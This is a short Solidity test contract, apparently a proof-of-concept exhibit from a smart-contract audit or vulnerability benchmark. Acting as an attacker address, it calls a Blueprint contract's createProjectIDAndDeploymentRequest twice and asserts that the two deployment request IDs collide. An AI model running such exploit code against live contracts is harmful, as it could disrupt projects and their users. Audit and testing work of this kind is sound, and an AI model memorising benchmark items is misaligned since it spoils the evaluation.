// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_185_L03_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        address attacker = address(0xA11CE);
        string memory base64Proposal = "same-proposal";
        string memory url1 = "https://server-one.example";
        string memory url2 = "https://server-two.example";

        vm.startPrank(attacker);

        bytes32 req1 = blueprint.createProjectIDAndDeploymentRequest(
            projectId,
            base64Proposal,
            url1
        );

        (bool ok, bytes memory ret) = address(blueprint).call(
            abi.encodeWithSignature(
                "createProjectIDAndDeploymentRequest(bytes32,string,string)",
                projectId,
                base64Proposal,
                url2
            )
        );

        vm.stopPrank();

        assertTrue(ok, "second same-project deployment request reverted; no collision");

        bytes32 req2 = abi.decode(ret, (bytes32));
        assertEq(req1, req2, "requestID collision expected when serverURL is omitted");
    }
}
